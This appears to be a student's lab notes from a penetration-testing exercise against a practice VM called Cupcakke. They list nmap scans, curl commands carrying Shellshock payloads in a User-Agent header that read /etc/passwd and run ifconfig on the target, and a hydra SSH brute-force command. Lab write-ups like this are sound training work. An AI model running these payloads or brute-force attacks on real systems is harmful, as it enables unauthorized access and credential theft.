# Activity 4.1
## Lab Description:
In this lab, we used passive recon to gather information to gain access to the VM Cupcakke, escalating privileges to retrieve text flags.

## Useful Commands:

* `nmap -p [PORT NUMBER] [IP ADDRESS]`:
* `nmap -F [IP ADDRESS]`:
* `nmap -sV -sC [IP ADDRESS]`:
* `nmap -sV -version-intensity 9 [IP ADDRESS]`:
* `nmap -A [IP ADDRESS]`:
* `sudo apt install python3-pip`:
* `sudo pip install nmaptocsv`:
* `TARGET=[IP ADDRESS] sudo nmap -sT -sV --tcp-ports=100 $TARGET -Pm -oG [TEXT FILE]`:
* `nmaptocsv -i [TEXT FILE] -d '.'`:
* `zcat [FILE] > [NEW FILE]`: Uses zcat to unzip a .gz file and extracts it to a new text file in the desire location
* `sudo nmap -sV -p [PORT NUMBER] --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ;  echo ; /usr/bin/whoami" [IP ADDRESS]"`:
* `sudo curl -H "User-Agent () { :; }; echo ; echo ; /bin/bash -c 'cat /etc/passwd'" bash -s :'' http://[IP ADDRESS]/cgi-bin/status`:
* `sudo curl -H "User-Agent () { :; }; echo ; echo ; /bin/bash -c 'cat /var/www/cgi-bin/status'" bash -s :'' http://[IP ADDRESS]/cgi-bin/status`:
* `sudo curl -H "User-Agent () { :; }; echo ; echo ; /bin/bash -c '/sbin/ifconfig'" bash -s :'' http://[IP ADDRESS]/cgi-bin/status`:
* `grep -i`: Case-insensitive search using grep
* `hydra -l [USERNAME] -P [TEXT FILE] [IP ADDRESS] -t 4 ssh`:
* `ssh [USERNAME]@[IP ADDRESS]`:
* `searchsploit [OS TYPE & VERSION]`: 

## Issues Encountered:
During off hours, I tried running my ping and fping scripts but they didn't work and I thought I had done something wrong with them. However, during class, my scripts began to run as intended as there were enough up hosts for the scripts to ping. As well, with fping, after greping for the up hosts I tried to remove the ICMP output when it printed to the CLI as I didn't want it those ICMP messages to be added to the IP text file. However, it turns out that those ICMP messages only appear in the terminal and did not output to the IP file.